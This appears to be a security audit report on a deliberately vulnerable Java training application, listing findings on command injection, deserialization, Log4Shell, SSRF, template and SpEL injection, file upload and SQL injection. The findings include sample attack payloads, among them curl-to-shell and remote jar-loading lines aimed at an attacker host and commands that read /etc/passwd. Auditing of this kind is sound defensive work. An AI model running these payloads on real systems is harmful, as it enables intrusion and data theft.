
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Unauthenticated RMI registry exposed on all interfaces enables remote deserialization (RCE)
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: `LocateRegistry.createRegistry(1099)` starts the RMI registry listening on **all network interfaces** (0.0.0.0:1099) with no authentication, no TLS, and no access control. The Java RMI registry accepts `bind`/`rebind` calls from any remote client, and the serialized `Remote` object it receives is deserialized inside the server process. An attacker who can reach port 1099 can therefore:
  1. Use the registry's `rebind`/`bind` operation to send a crafted serialized gadget-chain object (e.g. via `ysoserial`'s `CommonsCollections` payload) — the server deserializes it and executes arbitrary code as the JVM user.
  2. Alternatively, use the JRMP callback trick: bind a stub whose invocation points back to an attacker-controlled JRMP listener, causing the server to deserialize a malicious object stream from the attacker.

  The `exportObject(obj, 0)` call also exports the `Hello` implementation over an anonymous RMI port with no security manager/filter, so any client that can reach the host can invoke remote methods and trigger deserialization of the method arguments/return values.

  Impact: full remote code execution on the server host. Mitigation: bind the registry to loopback only (`LocateRegistry.createRegistry(1099, null, InetAddress.getByName("127.0.0.1"))`), place the service behind a firewall, and apply a deserialization filter (`java.rmi.server.RMIClassLoader` / `ObjectInputFilter`) plus `java.security.manager` restrictions to reject untrusted classes.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command executed via `sh -c`. An attacker requests `GET /codeinject?filepath=/tmp;cat /etc/passwd` (or `$(id)`, backticks, `|`, `&&`) and the shell interprets the metacharacters, allowing arbitrary command execution with the privileges of the application process (e.g. reading `/etc/passwd`, credentials, or achieving RCE).

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` HTTP header is concatenated into a shell command. Sending `Host: hacked;cat /etc/passwd` results in `sh -c "curl hacked;cat /etc/passwd"`, executing arbitrary commands. This is remotely exploitable with a single crafted HTTP request and no authentication.

### [HIGH] Bypassable shell-metacharacter filter still leads to command injection
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:53-57`
- **CWE**: CWE-78
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The "secured" variant still builds a shell command by string concatenation, so the security depends entirely on `SecurityUtil.cmdFilter` being a complete and correct denylist. Blacklist filtering of shell metacharacters is inherently bypassable (e.g. newline/tab-separated commands, `${IFS}`, encoded or alternate separators, or characters not covered by the filter), and any gap yields full command execution. The safe fix is to avoid `sh -c` and pass arguments as an array (e.g. `new ProcessBuilder("ls", "-la", path)`) with path validation.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: reflected `Origin` header with credentials enabled
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-346 (Origin Validation Error) / CWE-942 (Permissive Cross-domain Policy)
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint echoes the attacker-supplied `Origin` request header verbatim into `Access-Control-Allow-Origin` while also setting `Access-Control-Allow-Credentials: true`. There is no allow-list check, so any external site can issue a credentialed (cookie/session-bearing) cross-origin `GET` to `/cors/vuln/origin` and read the response body via `fetch(..., {credentials:'include'})`. Because the browser treats the reflected origin as trusted, the same-origin policy is bypassed and the victim's authenticated session data is exposed to the attacker's page (session riding / data exfiltration). The fix is to validate the origin against a strict allow-list and only echo it when it matches, or omit `Access-Control-Allow-Credentials` when using a wildcard.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Java Deserialization of Untrusted Cookie Data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:36-54`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded and passed straight into `ObjectInputStream.readObject()` with no class filtering or allow-list. Any client can set the cookie to a Base64-encoded ysoserial payload (e.g. CommonsCollections5) and achieve arbitrary code execution on the server. The endpoint's own Javadoc documents the exact exploit command.

### [HIGH] Blacklist-Based Deserialization Filter Is Bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:61-85`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "security" variant relies on a blacklist (`AntObjectInputStream`) to reject dangerous classes. Blacklist deserialization filters are inherently bypassable: gadget chains using classes not on the list, or using alternative transformers/decorators (e.g. `TemplatesImpl` bytecode variants, `BeanFactory`, `PriorityQueue`+`TransformingComparator` with non-blacklisted transformers), still deserialize successfully. The attacker simply retries with a different gadget chain until `readObject()` succeeds, yielding RCE. A strict allow-list (JEP 290 `ObjectInputFilter`) is required.

### [HIGH] Jackson `enableDefaultTyping()` Polymorphic Deserialization RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:88-98`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` makes Jackson honor the `@class` / `["com.sun.rowset.JdbcRowSetImpl", {...}]` type id embedded in the JSON, allowing instantiation of arbitrary classes. The `payload` request parameter is attacker-supplied, so a JNDI/LDAP or local class instantiation gadget (e.g. `JdbcRowSetImpl` with `dataSourceName=ldap://attacker/...`) triggers JNDI injection and remote code execution. `enableDefaultTyping()` should never be used with untrusted input; use `activateDefaultTyping` with a `PolymorphicTypeValidator` allow-list or avoid polymorphic typing entirely.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization of untrusted input enables Remote Code Execution (AutoType gadget)
- **File**: `src/main/java/org/oychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
@PostMapping("/deserialize")
@ResponseBody
public String Deserialize(@RequestBody String params) {
    try {
        JSONObject ob = JSON.parseObject(params);
        return ob.get("name").toString();
    } catch (Exception e) {
        return e.toString();
    }
}
```
- **Explanation**: The endpoint takes fully attacker-controlled JSON from the HTTP request body and passes it directly to `JSON.parseObject(String)`. Fastjson's default `ParserConfig` honours the `@type` field (autoType) unless it has been explicitly disabled or the library has been upgraded to a version with the autoType bypass fixes (>= 1.2.83 with `safeMode`, or 2.x with `autoTypeSupport` off). An attacker can therefore POST a payload such as the one embedded in this very file:
  `{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["..."],"_name":"lightless","_tfactory":{},"_outputProperties":{}}`
  which is deserialized into `TemplatesImpl`, triggering `defineTransletClasses()` and executing the embedded bytecode (`Runtime.exec("open -a Calculator")`). This yields unauthenticated remote code execution on the server. The `main()` method at line 33 (`JSON.parseObject(payload, Feature.SupportNonPublicField)`) confirms the project relies on the vulnerable autoType behaviour and even ships a working RCE gadget. Fix: upgrade fastjson to a patched version, enable `ParserConfig.getGlobalInstance().setSafeMode(true)` (or `addAccept("")`/deny-list), and never deserialize untrusted input into arbitrary types — parse into a concrete DTO class with `JSON.parseObject(params, MyDto.class)` and disable autoType.

### [LOW] Exception details returned to the client (information disclosure)
- **File**: `src/main/java/org/oychou/controller/Fastjson.java:26`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: Returning the raw exception message to the HTTP response leaks internal implementation details (class names, parser state, and in the autoType case the deserialization error text), which helps an attacker fingerprint the fastjson version and refine autoType bypass payloads. It should be replaced with a generic error message and the detail logged server-side.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Unrestricted file upload with path traversal (arbitrary file write)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `/file/upload` endpoint takes the client-supplied `file.getOriginalFilename()` verbatim and concatenates it to the upload directory with no sanitization, no extension whitelist and no content validation. An attacker can send a multipart part named `../../home/user/.ssh/authorized_keys` (or `../../../var/spool/cron/root`) and the server will write the attacker-controlled bytes to that path, escaping `/tmp/`. This yields arbitrary file write on the host, leading to remote code execution (cron, SSH keys, web shells, overwriting application jars/classes) or full compromise. The same unsanitized concatenation is repeated in the picture endpoint at line 144, where the traversal payload can be smuggled past the extension whitelist by placing the traversal segments before a whitelisted suffix (e.g. `x/../../../../var/www/html/shell.jpg`).

### [CRITICAL] Arbitrary file deletion via attacker-controlled path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-73
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
```
```java
private void deleteFile(String filePath) {
    File delFile = new File(filePath);
    if(delFile.isFile() && delFile.exists()) {
        if (delFile.delete()) {
```
- **Explanation**: `filePath` is built from the untrusted `getOriginalFilename()` and is passed to `deleteFile()`, which deletes any existing regular file at that path. An attacker uploads a file named `../../../../etc/passwd` (or any application file such as `../../../../var/lib/tomcat/webapps/ROOT/index.jsp`); the suffix check fails and the server deletes the targeted file. This is a remote arbitrary-file-deletion primitive usable for destructive DoS and for removing security controls (e.g. WAF rules, lock files, audit logs). The same sink is reachable at lines 125, 136 and 148.

### [HIGH] File written to disk before any validation (validation bypass / pre-auth file drop)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:93`
- **CWE**: CWE-434
- **Evidence**:
```java
File excelFile = convert(multifile);
...
private File convert(MultipartFile multiFile) throws Exception {
    ...
    randomFilePath = UPLOADED_FOLDER + uuid + suffix;
    File convFile = new File(randomFilePath);
    boolean ret = convFile.createNewFile();
    ...
    fos.write(multiFile.getBytes());
```
- **Explanation**: The uploaded content is persisted to `/tmp/<uuid><suffix>` before the suffix, MIME and image-content checks run. The suffix used for the temp file is also taken from the attacker-controlled filename, so an attacker can choose the extension of the file that lands on disk (e.g. `.jsp`, `.jspx`, `.war`) even though the request is later rejected. If the deployment serves `/tmp` or any directory where the temp file is reachable, or if the temp file is left behind when the process dies between `convert()` and `deleteFile(randomFilePath)`, the malicious file remains executable. Additionally `randomFilePath` is a `static` field shared across requests, so concurrent uploads can cause one request to delete another request's temp file (race condition), leaving unvalidated files on disk.

### [MEDIUM] Unhandled exception / denial of service on malformed filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-248
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf("."));
```
- **Explanation**: If the uploaded part has no `.` in its filename, `lastIndexOf(".")` returns `-1` and `substring(-1)` throws `StringIndexOutOfBoundsException`, which propagates out of the controller (the method declares `throws Exception`) and results in a 500 error. The same pattern exists in `convert()` at line 176. A trivially crafted request causes repeated unhandled exceptions and error-log flooding.

### [LOW] Uploaded file path disclosed in response and logs
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:154`
- **CWE**: CWE-200
- **Evidence**:
```java
return String.format("You successfully uploaded '%s'", filePath);
```
- **Explanation**: The absolute server-side storage path (including the upload directory layout) is echoed back to the client and written to the log, disclosing internal filesystem structure that assists an attacker in crafting the traversal payloads above.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] JWT session cookie missing HttpOnly flag
- **File**: `src/main/java/org/oychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token is stored in the `USER_COOKIE` cookie without calling `cookie.setHttpOnly(true)`. Any XSS flaw elsewhere in the application (or a malicious script injected into the page) can read `document.cookie` and exfiltrate the JWT to an attacker-controlled server, allowing full session/account takeover since the token is the sole credential used by `JwtUtils.getNicknameByJavaJwt`. The cookie also lacks an explicit `SameSite` attribute, further weakening CSRF protection for state-changing requests. Setting `HttpOnly` (and `SameSite=Strict/Lax`) would prevent script access to the token.

## src/main/java/org/joychou/controller/Log4j.java

### [HIGH] User-controlled input logged, enabling Log4Shell JNDI lookup (RCE)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-117 (Log Injection) — Log4Shell
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is taken directly from the HTTP request and passed unsanitized to `logger.error()`. The class comment itself documents the exploit: `http://localhost:8080/log4j?token=${jndi:ldap://127.0.0.1:1389/0iun75}`. If the deployed `log4j-core` version is vulnerable (2.0-beta9 through 2.14.1, or 2.15.0–2.16.0 without `log4j2.formatMsgNoLookups`/`log4j2.enableJndi` mitigation), the message pattern is expanded and the `${jndi:...}` lookup is resolved, causing the app to fetch and deserialize a remote LDAP/RMI object — unauthenticated remote code execution. The endpoint is exposed on any HTTP method with no authentication, so any anonymous internet client can trigger it. The `main()` method at line 25–26 confirms the intended JNDI payload path. Remediation: upgrade to log4j-core ≥ 2.17.1 (or ≥ 2.12.4 with the JMS/JNDI appenders removed), and never log raw request parameters.

### [MEDIUM] Log injection / forged log entries via unsanitized parameter
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-117
- **Evidence**:
```java
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-supplied string is written verbatim into the application log. Newlines and control characters allow an attacker to forge additional log lines, spoof other users' entries, hide traces of an intrusion, or poison downstream log-parsing/SIEM tooling (e.g. injecting a fake "login success" record or corrupting JSON/CSV log parsers). Input should be sanitized (strip CR/LF and control characters) or encoded before logging.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unrestricted file read via path traversal (arbitrary file disclosure)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27, 38-50`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
...
    private String getImgBase64(String imgFile) throws IOException {
        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
        }
```
- **Explanation**: The `/path_traversal/vul` endpoint takes the `filepath` request parameter and passes it directly to `new File(...)` / `Paths.get(...)` with no validation, canonicalization, or base-directory containment check. An unauthenticated attacker can request `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (as documented in the code comment) and the server will read and Base64-encode any file readable by the JVM process, returning it in the response body. This discloses sensitive system files, application configuration/credentials (e.g. `application.properties`, `application.yml`, keystores), and source code, enabling further compromise. The `f.exists() && !f.isDirectory()` check only confirms the target exists; it provides no restriction on which paths may be accessed.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via untrusted QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:20-29`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The request body is passed verbatim into `ExpressRunner.execute()` with no sandboxing, no whitelist of operators/methods, and no `QLExpressRunStrategy` hardening (unlike the `/sec` handler). QLExpress expressions support object construction and arbitrary Java method invocation, so an attacker can execute OS commands, e.g. `Runtime.getRuntime().exec("curl http://attacker/x|sh")` or load remote classes via `new java.net.URLClassLoader([new java.net.URL('http://attacker/')])` (exactly the scenario described in the file's own comment). The result is returned in the HTTP response, giving full remote code execution with the privileges of the application server.

### [MEDIUM] Sandbox bypass / arbitrary method invocation in "secured" expression endpoint
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:31-43`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The "secure" variant relies solely on a global static deny-list (`forbidInvokeSecurityRiskMethods`) plus a single allow-listed method. This is a blacklist approach: it blocks a fixed list of "security risk" methods but leaves the full QLExpress expression language (object instantiation, reflection, `getClass()`, `Class.forName`, static field access, etc.) available. Known QLExpress bypasses use reflection chains such as `''.getClass().getClassLoader()` / `Class.forName('java.lang.Runtime')` to reach `exec`, which is not covered by the deny-list. Additionally, `setForbidInvokeSecurityRiskMethods` is a JVM-wide static flag, so the security posture of the whole application depends on this endpoint being hit first and on global mutable state. The endpoint should not evaluate user-supplied expressions at all, or should use a strict allow-list of operators/functions with no Java interop.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Remote Command Execution via Runtime.exec with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:31`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation or allow-listing. Any unauthenticated caller can execute arbitrary OS commands on the server (e.g. `GET /rce/runtime/exec?cmd=id`), leading to full host compromise. The command output is even returned to the attacker, enabling data exfiltration.

### [CRITICAL] Command Injection via /bin/sh -c with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:63`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/ProcessBuilder")
public String processBuilder(String cmd) {
    ...
    String[] arrCmd = {"/bin/sh", "-c", cmd};
    ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
    Process p = processBuilder.start();
```
- **Explanation**: The `cmd` parameter is interpolated into a shell invocation (`/bin/sh -c`), so shell metacharacters (`;`, `|`, `&&`, backticks) allow chaining arbitrary commands. The endpoint is unauthenticated and returns stdout, so an attacker gains interactive remote shell execution on the host.

### [CRITICAL] Remote Code Execution via GroovyShell evaluation of request parameter
- **File**: `src/main/java/org/joychou/controller/Rce.java:127`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` HTTP parameter is evaluated as arbitrary Groovy code. An attacker can call `"id".execute()` or use `Runtime.getRuntime().exec(...)` to run OS commands, read/write files, and fully compromise the server. No authentication or sandboxing is present.

### [CRITICAL] Unsafe YAML Deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:111`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` uses the default (unsafe) `Constructor`, which instantiates arbitrary Java classes from the YAML payload. A crafted payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/evil.jar"]]]]` causes the server to load and execute attacker-supplied code — full RCE. The endpoint is unauthenticated and reachable via GET.

### [HIGH] Server-Side Request Forgery / Remote Script Loading via Nashorn `load()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:95`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/jscmd")
public void jsEngine(String jsurl) throws Exception{
    ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
    Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
    String cmd = String.format("load(\"%s\")", jsurl);
    engine.eval(cmd, bindings);
}
```
- **Explanation**: The `jsurl` parameter is embedded into a JavaScript `load()` call, so the server fetches and executes a remote script from an attacker-controlled URL. This is both SSRF (the server can be used to probe internal hosts/metadata services) and RCE, since the loaded script can call `java.lang.Runtime.getRuntime().exec(...)`. The unescaped interpolation also permits JavaScript string injection (e.g. `"); ...//`).

### [LOW] Exception details leaked to the client
- **File**: `src/main/java/org/joychou/controller/Rce.java:53`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    return e.toString();
}
```
- **Explanation**: Raw exception messages (including stack/file paths and command output) are returned in the HTTP response, aiding reconnaissance and giving the attacker feedback on failed injection attempts.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL statement executed with `Statement.executeQuery()`. An unauthenticated attacker can send `username=joychou' or '1'='1` to dump all rows, or use `UNION SELECT`/`ORDER BY`/`SLEEP()` payloads to extract arbitrary data, bypass authentication logic, or blind-inject via time-based techniques. The endpoint also returns the `username:password` pairs of matched rows, so a successful injection directly leaks all user credentials. The full SQL text (including injected payload) is also written to the application log.

### [CRITICAL] SQL Injection via misused PreparedStatement (no placeholder binding)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);

logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the user input is concatenated into the SQL string before preparation and no `?` placeholder is bound, so the parameterization provides no protection. The same injection payloads (`' or '1'='1`, `UNION SELECT`, time-based `SLEEP()`) work identically, allowing full table extraction and credential disclosure of the `users` table.

### [HIGH] SQL Injection through MyBatis mapper calls with unsanitized user input
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
...
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
...
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: Raw request parameters are passed unfiltered into MyBatis mapper methods whose names and the file's own documentation (`select * from users where username = 'joychou' or '1'='1'`, `order by id desc--`) indicate the mapper XML interpolates them with `${}` rather than `#{}`. An attacker can inject `' or '1'='1` to dump all users (including password fields returned in the `User` objects) or, via the `sort` parameter, inject arbitrary SQL such as `id desc--` / `IF(1=1,SLEEP(5),0)` for blind/time-based extraction. Note that the `sec04` endpoint applies `SecurityUtil.sqlFilter` (blacklist-based) to the same mapper method, confirming the mapper itself does not parameterize the value.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unrestricted SSRF via user-supplied URL (file://, internal network)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to the HTTP client with no protocol allow-list, no host/IP validation and no SSRF hook. An attacker can request `file:///etc/passwd` to read local files, or `http://127.0.0.1:8080/...` / `http://169.254.169.254/latest/meta-data/` to reach internal services and cloud metadata endpoints, exfiltrating the response. The same pattern is repeated at `/ssrf/HttpURLConnection/vuln` (line 87), `/ssrf/HttpSyncClients/vuln` (line 265), `/ssrf/restTemplate/vuln1` (line 277), `/ssrf/restTemplate/vuln2` (line 285) and `/ssrf/hutool/vuln` (line 298), all of which forward the raw parameter to `HttpUtils`/`httpService`/`HttpUtil.get` without validation.

### [CRITICAL] Arbitrary local file read and header injection via openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        ...
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
            URL u = new URL(url);
            ...
            inputStream = u.openStream(); // send request
```
- **Explanation**: `new URL(url).openStream()` supports the `file:` protocol, so `url=file:///etc/passwd` (or any local file such as application configuration/keys) is streamed back to the attacker. Additionally the filename derived from the URL is injected unescaped into the `content-disposition` response header, allowing CRLF/header injection and response splitting when the URL contains CR/LF characters.

### [HIGH] DNS-rebinding SSRF bypass in dnsrebind endpoint
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The check is performed once on the URL string, then the request is made separately, so an attacker controlling DNS (TTL 0) can return a public IP during validation and `127.0.0.1`/internal IP at connection time (classic DNS rebinding). The global JVM property change also affects all other DNS caching in the application.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) in Apache Velocity leading to Remote Code Execution
- **File**: `src/main/java/org/oychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed verbatim into `Velocity.evaluate()` as the template source, with no sanitization, allow-listing, or sandboxing. Velocity templates are not a safe data format: an attacker can use reflection-based directives to reach arbitrary Java classes and execute OS commands, e.g. `GET /ssti/velocity?template=%23set($e=%22e%22);$e.getClass().forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22,null).invoke(null,null).exec(%22id%22)` (as documented in the code's own comment). This yields full remote code execution on the server with the privileges of the application process, allowing data exfiltration, lateral movement, and complete host compromise. The fix is to never evaluate user-controlled input as a template — use fixed templates with user data supplied only as context values, or apply a restricted/secure Velocity configuration (e.g. `SecureUberspector` with an allow-list of classes/methods) and disable introspection-based directives.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] Remote Code Execution via SpEL Injection (untrusted expression evaluation)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:25-27`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The HTTP request parameter `value` is passed directly to `SpelExpressionParser.parseExpression()` and evaluated with the default `StandardEvaluationContext`, which permits type references, method invocation, and constructor calls. An attacker can send a request such as `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec('id')` (or `new java.lang.ProcessBuilder(...).start()`) to execute arbitrary OS commands with the privileges of the application server, leading to full server compromise, data theft, and lateral movement.

### [CRITICAL] Remote Code Execution via SpEL Template Injection
- **File**: `src/main/java/org/joychou/controller/SpEL.java:36-41`
- **CWE**: CWE-917
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: The user-controlled `value` parameter is parsed as a SpEL template and evaluated in a fully permissive `StandardEvaluationContext`. An attacker submits `value=#{T(java.lang.Runtime).getRuntime().exec('id')}` to achieve arbitrary command execution on the server. The result of the expression is also echoed back in the HTTP response, enabling blind-to-visible exploitation and data exfiltration.

## src/main/java/org/joychou/controller/URLRedirect.java

